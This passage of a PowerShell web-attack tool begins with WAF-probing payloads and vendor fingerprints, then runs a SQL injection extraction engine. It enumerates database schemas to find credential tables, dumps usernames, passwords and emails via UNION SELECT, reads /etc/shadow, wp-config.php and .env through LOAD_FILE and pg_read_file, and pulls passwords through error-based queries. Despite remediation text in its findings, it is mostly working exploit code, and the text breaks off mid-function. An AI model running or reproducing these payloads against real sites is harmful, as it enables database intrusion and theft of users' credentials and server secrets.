        @{param='id'; value="' WAITFOR DELAY '0:0:5'-- "}
        @{param='id'; value="1' AND 1=1-- "}
        @{param='id'; value='<script>alert(1)</script>'}
        @{param='id'; value='../../etc/passwd'}
        @{param='id'; value="'" + 'x' * 5000}
    )

    $wafSignatures = @(
        @{name='Cloudflare'; patterns=@('cloudflare-nginx','cf-ray','__cfduid','cf-wrapper','cloudflare.com')}
        @{name='ModSecurity'; patterns=@('ModSecurity','NOYB','This error was generated by ModSecurity','mod_security')}
        @{name='AWS WAF'; patterns=@('AWS-WAF','awswaf','x-amzn-ErrorType','x-amzn-RequestId','AWSALB')}
        @{name='F5 BIG-IP ASM'; patterns=@('F5','BIG-IP','ASM','TSwaf','x-asm-version','The requested URL was rejected')}
        @{name='Akamai'; patterns=@('akamai','AkamaiGHost','Akamai-Origin-Hop','X-Akamai-Transformed')}
        @{name='Imperva/Incapsula'; patterns=@('Incapsula','imperva','X-CDN','X-Iinfo','visid_incap')}
        @{name='Sucuri'; patterns=@('Sucuri','X-Sucuri-ID','x-sucuri-cache','sucuri.net','cloudproxy')}
        @{name='Barracuda'; patterns=@('Barracuda','barracuda','x-barracuda')}
        @{name='Wordfence'; patterns=@('Wordfence','Generated by Wordfence','broke a security rule','wfBlock')}
        @{name='Fortinet/FortiWeb'; patterns=@('FortiWeb','fortiwaf','X-FortiWeb','x-forti')}
        @{name='Citrix NetScaler'; patterns=@('NS-','NetScaler','ns_af','X-NetScaler')}
        @{name='Radware'; patterns=@('Radware','X-RW','X-ASF')}
        @{name='Varnish'; patterns=@('Varnish','X-Varnish','X-Cache.*HIT','X-Cache.*MISS')}
        @{name='Nginx WAF'; patterns=@('nginx.*waf','ngx_waf','X-WAF')}
        @{name='WebKnight'; patterns=@('WebKnight','webknight')}
        @{name='Microsoft IIS URL Rewrite'; patterns=@('X-Powered-By.*URL Rewrite','IIS.*UrlScan')}
    )

    $baselineResp = Invoke-SafeRequest -Uri "$baseUrl/" -Timeout 12 -NoCache
    $baselineLen = if ($baselineResp -and $baselineResp.Content) { $baselineResp.Content.Length } else { 500 }
    $baselineHeaders = @{}
    if ($baselineResp -and $baselineResp.Headers) { foreach ($h in $baselineResp.Headers.Keys) { $baselineHeaders[$h] = $baselineResp.Headers[$h] } }

    $wafDetected = @{}; $blockedCount = 0; $blockedStatuses = @{}

    foreach ($wp in $wafPayloads) {
        $testUrl = "$baseUrl`?$($wp.param)=$([System.Net.WebUtility]::UrlEncode($wp.value))"
        try {
            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 12 -NoCache
            if (-not $resp) { $blockedCount++; continue }

            $status = $resp.StatusCode
            $body = if ($resp.Content) { $resp.Content } else { '' }
            $respHeaders = @{}
            if ($resp.Headers) { foreach ($h in $resp.Headers.Keys) { $respHeaders[$h] = $resp.Headers[$h] } }

            $isBlocked = ($status -eq 403 -or $status -eq 406 -or $status -eq 429 -or $status -eq 503) -or
                         ($body.Length -le 10) -or
                         ($body -match '(?i)(blocked|rejected|denied|forbidden|access.?denied|bad.?request|malicious|suspicious|attack|exploit|penetration|waf|security.?rule|violation|rule.?triggered)') -or
                         ($body -match '(?i)(your IP|rate.?limit|too.?many.?requests|unusual.?activity|automated.?request)')

            if ($isBlocked) {
                $blockedCount++
                $blockedStatuses[$status] = if ($blockedStatuses.ContainsKey($status)) { $blockedStatuses[$status] + 1 } else { 1 }

                $allHeaderStr = ($respHeaders.Keys | ForEach-Object { "$_ : $($respHeaders[$_])" }) -join "`n"

                foreach ($ws in $wafSignatures) {
                    if ($wafDetected.ContainsKey($ws.name)) { continue }
                    foreach ($pattern in $ws.patterns) {
                        if ($allHeaderStr -match $pattern -or $body -match $pattern) {
                            $wafDetected[$ws.name] = $true
                            Write-Log "WAF detected: $($ws.name)" 'Yellow' '!'
                            break
                        }
                    }
                }
            }
        } catch { $blockedCount++ }
    }

    if ($wafDetected.Count -gt 0) {
        $wafNames = ($wafDetected.Keys | Sort-Object) -join ', '
        Write-Log "WAF detected: $wafNames ($blockedCount/$($wafPayloads.Count) blocked)" 'Red' '!'
        $results += Add-Finding -Type 'WAF Detection' -Severity 'Info' -Domain $Domain -Url $baseUrl -Finding "Web Application Firewall detected: $wafNames" -Detail "WAF identified: $wafNames. Blocked $blockedCount of $($wafPayloads.Count) malicious payloads." -Recommendation 'Document WAF presence for context; test WAF bypass techniques; consider WAF rules for further testing requests' -Confidence 90
    } elseif ($blockedCount -gt 3) {
        Write-Log "WAF likely present (generic): $blockedCount/$($wafPayloads.Count) blocked" 'Yellow' '!'
        $results += Add-Finding -Type 'WAF Detection' -Severity 'Info' -Domain $Domain -Url $baseUrl -Finding 'Web Application Firewall likely present (generic detection)' -Detail "Blocked $blockedCount of $($wafPayloads.Count) malicious payloads. No specific WAF signature identified." -Recommendation 'Investigate further to identify WAF vendor; adjust testing approach accordingly' -Confidence 65
    } else {
        Write-Log "No WAF detected ($blockedCount/$($wafPayloads.Count) blocked)" 'Gray' '-'
    }

    return $results
}

function Start-SQLiDataExtraction {
    param([string]$Url,[string]$Domain='',[switch]$Deep,[switch]$CredentialExtraction,[string]$ParamName='',[string]$ParamValue='')
    Write-Log '=== SQL INJECTION DATA EXTRACTION ENGINE ===' 'Green' '!'
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }
    if ([string]::IsNullOrEmpty($Url) -and $Domain) { $Url = "https://$Domain" }
    if (-not $Url.StartsWith('http')) { $Url = "https://$Url" }
    $allResults = New-Object System.Collections.ArrayList
    $extraction = Invoke-SQLiSchemaExtraction -Url $Url -Domain $Domain -Deep:$Deep -ParamName $ParamName -ParamValue $ParamValue -CredentialExtraction:$CredentialExtraction
    foreach ($f in $extraction) { $null = $allResults.Add($f) }
    $credExtract = Invoke-SQLiCredentialExtraction -Url $Url -Domain $Domain -Deep:$Deep -ParamName $ParamName -ParamValue $ParamValue
    foreach ($f in $credExtract) { $null = $allResults.Add($f) }
    $fileExtract = Invoke-SQLiFileExtraction -Url $Url -Domain $Domain -Deep:$Deep
    foreach ($f in $fileExtract) { $null = $allResults.Add($f) }
    $errorExtract = Invoke-SQLiErrorDataExtraction -Url $Url -Domain $Domain -Deep:$Deep
    foreach ($f in $errorExtract) { $null = $allResults.Add($f) }
    Write-Log "Data extraction complete. Total findings: $($allResults.Count)" 'Green' '+'
    return $allResults.ToArray()
}

function Invoke-SQLiSchemaExtraction {
    param([string]$Url,[string]$Domain='',[switch]$Deep,[switch]$CredentialExtraction,[string]$ParamName='',[string]$ParamValue='')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain)) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }
    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]; $params = @{}
    if (-not [string]::IsNullOrEmpty($ParamName) -and -not [string]::IsNullOrEmpty($ParamValue)) { $params[$ParamName] = $ParamValue }
    elseif ($parsed.Query) { ($parsed.Query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}} }
    else { $params['id'] = '1' }
    Write-Log 'Enumerating database schema to find credential tables...' 'Cyan' '*'
    $schemaQueries = @(
        @{name='MySQL Tables'; db='MySQL'; q="' UNION SELECT TABLE_NAME,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_SCHEMA=DATABASE()-- "}
        @{name='MySQL Columns Users'; db='MySQL'; q="' UNION SELECT COLUMN_NAME,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME IN ('users','admins','accounts','customers','members','credentials','logins','employees','staff','auth','user','admin','login','password','passwords','sessions','tokens','profiles','registrations','membership','people','person','contact','contacts')-- "}
        @{name='MySQL All Tables'; db='MySQL'; q="' UNION SELECT TABLE_NAME,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM INFORMATION_SCHEMA.TABLES-- "}
        @{name='MSSQL Tables'; db='MSSQL'; q="' UNION SELECT TABLE_NAME,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM INFORMATION_SCHEMA.TABLES-- "}
        @{name='MSSQL Columns Users'; db='MSSQL'; q="' UNION SELECT COLUMN_NAME,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME IN ('users','admins','accounts','customers','members','credentials','logins','employees','staff','auth','user','admin','login','password','passwords','sessions','tokens')-- "}
        @{name='PostgreSQL Tables'; db='PostgreSQL'; q="' UNION SELECT table_name,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM information_schema.tables WHERE table_schema='public'-- "}
        @{name='PostgreSQL Columns'; db='PostgreSQL'; q="' UNION SELECT column_name,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM information_schema.columns WHERE table_name IN ('users','admins','accounts','customers','members','credentials','logins','employees','staff','auth','user','admin','login','password','passwords','sessions','tokens')-- "}
        @{name='Oracle Tables'; db='Oracle'; q="' UNION SELECT TABLE_NAME,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM ALL_TABLES WHERE ROWNUM<=50-- "}
        @{name='Oracle Columns'; db='Oracle'; q="' UNION SELECT COLUMN_NAME,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM ALL_TAB_COLUMNS WHERE TABLE_NAME IN ('USERS','ADMINS','ACCOUNTS','CUSTOMERS','MEMBERS','CREDENTIALS','LOGINS','EMPLOYEES','STAFF','AUTH','PASSWORDS','TOKENS')-- "}
        @{name='SQLite Tables'; db='SQLite'; q="' UNION SELECT name,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM sqlite_master WHERE type='table'-- "}
        @{name='SQLite Columns'; db='SQLite'; q="' UNION SELECT sql,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM sqlite_master WHERE name IN ('users','admins','accounts','customers','members','credentials','logins','employees','staff','auth','user','admin','login','password','passwords','sessions','tokens')-- "}
    )
    $credentialTables = @('users','admins','accounts','customers','members','credentials','logins','employees','staff','auth','user','admin','login','password','passwords','sessions','tokens','profiles','registrations','membership','people','person','contacts','wp_users','wp_usermeta','aspnet_Users','aspnet_Membership','auth_user','auth_group','user_accounts','admin_users','admin_accounts','staff_users','employee_data','customer_data')
    foreach ($sq in $schemaQueries) {
        $pname = ($params.Keys | Select-Object -First 1); $pval = $params[$pname]
        $columnCount = 7
        $parts = @(); for ($j = 1; $j -le 10; $j++) { $parts += 'NULL' }; $null
        $testPayload = "$pval' UNION SELECT $(($parts[0..6]) -join ',')-- "
        $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($testPayload))"
        try { $tr = Invoke-SafeRequest -Uri $testUrl -Timeout 12 -NoCache; if ($tr -and $tr.Content -notmatch '(?i)(error|syntax|unexpected|mismatch)') { } } catch {}
        $injected = "$pval$($sq.q)"
        $testUrl2 = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"
        try {
            $resp = Invoke-SafeRequest -Uri $testUrl2 -Timeout 15 -NoCache
            if ($resp -and $resp.Content) {
                $body = $resp.Content; $cleaned = $body -replace '<[^>]+>',' ' -replace '\s+',' ' -replace '&[^;]+;',''
                $words = $cleaned -split '\s+' | Where-Object { $_.Length -gt 2 -and $_ -notmatch '^\d+$' -and $_ -ne 'NULL' -and $_ -ne 'null' -and $_ -notmatch '(?i)(html|body|div|http|https|www|com|org|net|table|thead|tbody|tr|td|th|style|script|meta)' }
                if ($words.Count -gt 0) {
                    $foundItems = @(); foreach ($w in $words) { if ($w.Trim() -and $w -notin $foundItems -and $foundItems.Count -lt 20) { $foundItems += $w.Trim() } }
                    if ($foundItems.Count -gt 0) {
                        $itemsStr = $foundItems -join ', '
                        Write-Log "  [SCHEMA] $($sq.name): $itemsStr" 'Green' '+'
                        $null = Add-Finding -Type 'SQL Injection/Schema' -Severity 'High' -Domain $Domain -Url $testUrl2 -Finding "Database schema extracted: $($sq.name)" -Detail "Extracted schema data: $itemsStr" -Recommendation 'Use the extracted table/column names to target credential extraction' -Confidence 75
                    }
                }
            }
        } catch {}
    }
    Write-Log 'Schema enumeration complete' 'Green' '*'
    return $results
}

function Invoke-SQLiCredentialExtraction {
    param([string]$Url,[string]$Domain='',[switch]$Deep,[string]$ParamName='',[string]$ParamValue='')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain)) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }
    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]; $params = @{}
    if (-not [string]::IsNullOrEmpty($ParamName) -and -not [string]::IsNullOrEmpty($ParamValue)) { $params[$ParamName] = $ParamValue }
    elseif ($parsed.Query) { ($parsed.Query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}} }
    else { $params['id'] = '1' }
    $credentialQueries = @(
        @{name='MySQL users SELECT (7 col)'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL FROM users-- "; t='users'}
        @{name='MySQL users SELECT (8 col)'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL FROM users-- "; t='users'}
        @{name='MySQL users SELECT (9 col)'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL FROM users-- "; t='users'}
        @{name='MySQL users SELECT (10 col)'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users-- "; t='users'}
        @{name='MySQL admins SELECT (7 col)'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL FROM admins-- "; t='admins'}
        @{name='MySQL accounts SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM accounts-- "; t='accounts'}
        @{name='MySQL wp_users SELECT'; db='MySQL'; q="' UNION SELECT user_login,user_pass,user_email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM wp_users-- "; t='wp_users'}
        @{name='MySQL customers SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM customers-- "; t='customers'}
        @{name='MySQL credentials SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM credentials-- "; t='credentials'}
        @{name='MySQL logins SELECT'; db='MySQL'; q="' UNION SELECT username,password,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM logins-- "; t='logins'}
        @{name='MySQL members SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM members-- "; t='members'}
        @{name='MySQL employees SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM employees-- "; t='employees'}
        @{name='MySQL staff SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM staff-- "; t='staff'}
        @{name='MySQL auth_user SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM auth_user-- "; t='auth_user'}
        @{name='MySQL aspnet_Users SELECT'; db='MySQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM aspnet_Users-- "; t='aspnet_Users'}
        @{name='MSSQL users SELECT'; db='MSSQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users-- "; t='users'}
        @{name='MSSQL admins SELECT'; db='MSSQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM admins-- "; t='admins'}
        @{name='MSSQL aspnet_Users SELECT'; db='MSSQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM aspnet_Users-- "; t='aspnet_Users'}
        @{name='MSSQL aspnet_Membership SELECT'; db='MSSQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM aspnet_Membership-- "; t='aspnet_Membership'}
        @{name='MSSQL logins SELECT'; db='MSSQL'; q="' UNION SELECT username,password,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM logins-- "; t='logins'}
        @{name='PostgreSQL users SELECT'; db='PostgreSQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users-- "; t='users'}
        @{name='PostgreSQL admins SELECT'; db='PostgreSQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM admins-- "; t='admins'}
        @{name='PostgreSQL auth_user SELECT'; db='PostgreSQL'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM auth_user-- "; t='auth_user'}
        @{name='Oracle users SELECT'; db='Oracle'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users WHERE ROWNUM<=10-- "; t='users'}
        @{name='SQLite users SELECT'; db='SQLite'; q="' UNION SELECT username,password,email,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM users-- "; t='users'}
    )
    $pname = ($params.Keys | Select-Object -First 1); $pval = $params[$pname]; $foundData = $false
    if ($CredentialExtraction) { Write-Log 'CREDENTIAL EXTRACTION MODE: Targeting credential tables...' 'Magenta' '!' }
    else { Write-Log 'Testing credential table extraction via UNION...' 'Cyan' '*' }
    foreach ($cq in $credentialQueries) {
        if ($foundData -and -not $Deep) { break }
        $injected = "$pval$($cq.q)"
        $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"
        try {
            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 15 -NoCache
            if ($resp -and $resp.Content) {
                $body = $resp.Content; $cleaned = $body -replace '<[^>]+>',' ' -replace '\s+',' ' -replace '&[^;]+;',''
                $credPatterns = @('(?i)(root\@|admin\@|user\@|test\@|info\@|mail\@|support\@|contact\@|webmaster\@|postmaster\@|hostmaster\@|admin|administrator|root|test|user|guest|operator|demo|manager|supervisor|sales|support|info|mail|webmaster|noreply|no-reply|contact|service)')
                $hasData = $false
                foreach ($cp in $credPatterns) { if ($cleaned -match $cp) { $hasData = $true; break } }
                if ($hasData) {
                    $foundData = $true
                    $credWords = $cleaned -split '\s+' | Where-Object { $_.Length -gt 3 -and $_ -notmatch '(?i)(html|body|div|http|https|www|com|org|net|table|thead|tbody|tr|td|th|style|script|meta|class|id|span|xml|json|string|null|array|object|number|boolean|integer|float|double|border|width|height|color|font|text|align|padding|margin|background|display|position|absolute|relative|fixed|inline|block|flex|grid)'-and $_ -notmatch '^\d+$' -and $_ -ne 'NULL' -and $_ -ne 'null' -and $_ -notmatch '^[a-f0-9]{32,}$' }
                    if ($credWords.Count -gt 0) {
                        Write-Log "  [CREDENTIALS] $($cq.name)" 'Red' '!'
                        Write-Log "  Found in table '$($cq.t)': $($credWords -join ', ')" 'Red' '!'
                        $wordsPreview = ($credWords | Select-Object -First 10) -join ', '
                        $null = Add-Finding -Type 'SQL Injection/Credentials' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding "ACCESS CREDENTIALS EXTRACTED from table '$($cq.t)'" -Detail "Extracted credential data via UNION SELECT: $wordsPreview" -Recommendation 'IMMEDIATELY rotate ALL credentials found; force password reset for ALL users; audit database access logs; fix SQL injection; implement prepared statements; conduct full security audit' -Confidence 85
                    }
                    if ($cleaned -match '([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})') {
                        $emailsFound = @(); $em = [regex]::Matches($body, '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}') | ForEach-Object { $_.Value } | Where-Object { $_ -notin $emailsFound -and $emailsFound.Count -lt 20 }; $emailsFound += $em
                        if ($emailsFound.Count -gt 0) {
                            Write-Log "  [EMAILS] $($emailsFound -join ', ')" 'Yellow' '!'
                            $null = Add-Finding -Type 'SQL Injection/Credentials' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding "Email addresses extracted: $($emailsFound.Count) found" -Detail "Emails: $($emailsFound -join ', ')" -Recommendation 'Notify affected users of potential data breach' -Confidence 85
                        }
                    }
                    if ($cleaned -match '(?i)(\$2[aby]\$\d+\$|password|passwd|pswd|hash|md5|sha1|sha256|sha512|pbkdf2|bcrypt|scrypt|argon2)') {
                        Write-Log '  [PASSWORD HASHES] Identified in extracted data' 'Red' '!'
                    }
                }
            }
        } catch {}
    }
    if (-not $foundData) { Write-Log 'No credential data extracted via UNION queries' 'Yellow' '-' }
    Write-Log 'Credential extraction complete' 'Green' '*'
    return $results
}

function Invoke-SQLiFileExtraction {
    param([string]$Url,[string]$Domain='',[switch]$Deep)
    $results = @()
    if ([string]::IsNullOrEmpty($Domain)) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }
    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]; $params = @{}
    if ($parsed.Query) { ($parsed.Query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}} }
    else { $params['id'] = '1' }
    Write-Log 'Attempting to read sensitive files for credentials via DB file read functions...' 'Cyan' '*'
    $fileReadQueries = @(
        @{name='MySQL LOAD_FILE /etc/passwd'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/etc/passwd'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE /etc/shadow'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/etc/shadow'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE /etc/hosts'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/etc/hosts'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE /etc/my.cnf'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/etc/my.cnf'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE /etc/mysql/my.cnf'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/etc/mysql/my.cnf'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE C:\Windows\win.ini'; db='MySQL'; q="' UNION SELECT LOAD_FILE('C:\\\\windows\\\\win.ini'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE config.php'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/var/www/html/config.php'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE wp-config.php'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/var/www/html/wp-config.php'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MySQL LOAD_FILE .env'; db='MySQL'; q="' UNION SELECT LOAD_FILE('/var/www/html/.env'),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='PostgreSQL pg_read_file /etc/passwd'; db='PostgreSQL'; q="' UNION SELECT pg_read_file('/etc/passwd',0,10000),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='PostgreSQL pg_read_file /etc/hosts'; db='PostgreSQL'; q="' UNION SELECT pg_read_file('/etc/hosts',0,5000),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='PostgreSQL pg_read_file config.php'; db='PostgreSQL'; q="' UNION SELECT pg_read_file('/var/www/html/config.php',0,5000),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- "}
        @{name='MSSQL OPENROWSET BULK'; db='MSSQL'; q="' UNION SELECT BulkColumn,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL FROM OPENROWSET(BULK 'C:\inetpub\wwwroot\web.config',SINGLE_CLOB) AS x-- "}
    )
    $pname = ($params.Keys | Select-Object -First 1); $pval = $params[$pname]
    foreach ($fr in $fileReadQueries) {
        $injected = "$pval$($fr.q)"
        $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"
        try {
            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 20 -NoCache
            if ($resp -and $resp.Content -and $resp.Content.Length -gt 200) {
                $bodyClean = $resp.Content -replace '<[^>]+>',' ' -replace '\s+',' ' -replace '&[^;]+;',''
                $signaturePatterns = @('root:.*:0:0:', 'nobody:x:', 'daemon:x:', '127\.0\.0\.1', 'localhost', 'DB_NAME', 'DB_USER', 'DB_PASSWORD', 'wp-config', 'define\(', 'APP_KEY=', 'APP_ENV=', 'mysql_native_password', 'authentication_string')
                $matchedSig = $false
                foreach ($sp in $signaturePatterns) { if ($bodyClean -match $sp) { $matchedSig = $sp; break } }
                if ($matchedSig -or $resp.Content.Length -gt 500) {
                    $contentPreview = $resp.Content.Substring(0, [Math]::Min(300, $resp.Content.Length))
                    Write-Log "  [FILE READ] $($fr.name) - file content retrieved!" 'Red' '!'
                    $severity = 'Critical'; $rec = 'Immediately fix SQL injection; restrict database file read permissions; apply principle of least privilege'
                    if ($fr.name -match '(passwd|shadow|hosts)') { $rec = 'Restrict LOAD_FILE/pg_read_file privileges; remove file read from database users; apply least privilege' }
                    if ($fr.name -match '(config|\.env|wp-config)') { $rec = 'IMMEDIATELY rotate all database credentials exposed in config files; move sensitive config outside webroot; fix SQL injection' }
                    $null = Add-Finding -Type 'SQL Injection/File Read' -Severity $severity -Domain $Domain -Url $testUrl -Finding "Database file read succeeded: $($fr.name)" -Detail "Successfully read file via SQL injection. Content preview: $contentPreview" -Recommendation $rec -Confidence 90
                }
            }
        } catch {}
    }
    Write-Log 'File extraction attempts complete' 'Green' '*'
    return $results
}

function Invoke-SQLiErrorDataExtraction {
    param([string]$Url,[string]$Domain='',[switch]$Deep)
    $results = @()
    if ([string]::IsNullOrEmpty($Domain)) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }
    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]; $params = @{}
    if ($parsed.Query) { ($parsed.Query.TrimStart('?') -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$params[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}} }
    else { $params['id'] = '1' }
    Write-Log 'Attempting error-based data extraction (MySQL ExtractValue/UpdateXML)...' 'Cyan' '*'
    $errorDataQueries = @(
        @{name='MySQL ExtractValue Version'; q="' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))-- "; db='MySQL'}
        @{name='MySQL ExtractValue User'; q="' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user())))-- "; db='MySQL'}
        @{name='MySQL ExtractValue Database'; q="' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))-- "; db='MySQL'}
        @{name='MySQL ExtractValue Users'; q="' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(username) FROM users)))-- "; db='MySQL'}
        @{name='MySQL ExtractValue Passwords'; q="' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(password) FROM users)))-- "; db='MySQL'}
        @{name='MySQL UpdateXML Version'; q="' AND UPDATEXML(1,CONCAT(0x7e,(SELECT @@version)),1)-- "; db='MySQL'}
        @{name='MySQL UpdateXML User'; q="' AND UPDATEXML(1,CONCAT(0x7e,(SELECT user())),1)-- "; db='MySQL'}
        @{name='MySQL UpdateXML Users'; q="' AND UPDATEXML(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(username) FROM users)),1)-- "; db='MySQL'}
        @{name='MySQL Double Query Error'; q="' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT @@version),0x7e,FLOOR(RAND()*2))x FROM INFORMATION_SCHEMA.TABLES GROUP BY x)a)-- "; db='MySQL'}
    )
    $pname = ($params.Keys | Select-Object -First 1); $pval = $params[$pname]
    foreach ($eq in $errorDataQueries) {
        $injected = "$pval$($eq.q)"
        $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"
        try {
            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 15 -NoCache
            if ($resp -and $resp.Content) {
                $body = $resp.Content
                $extractPatterns = @('~([^~]+)~', "Duplicate entry '([^']+)'", 'error.*in.*([a-zA-Z0-9_@\.\-]+)', 'XML.*([a-zA-Z0-9_\.@\-]+)')
                foreach ($ep in $extractPatterns) {
                    if ($body -match $ep) {
                        $extracted = $Matches[1]; $extractedClean = $extracted -replace '~',''
                        if ($extractedClean.Length -gt 2 -and $extractedClean.Length -lt 200) {
                            Write-Log "  [ERROR EXTRACT] $($eq.name): $extractedClean" 'Green' '+'
                            $null = Add-Finding -Type 'SQL Injection/Error Extraction' -Severity 'High' -Domain $Domain -Url $testUrl -Finding "Error-based data extracted: $($eq.name)" -Detail "Extracted data: $extractedClean" -Recommendation 'Fix SQL injection; suppress detailed error messages; use prepared statements' -Confidence 85
                            break
                        }
                    }
                }
            }
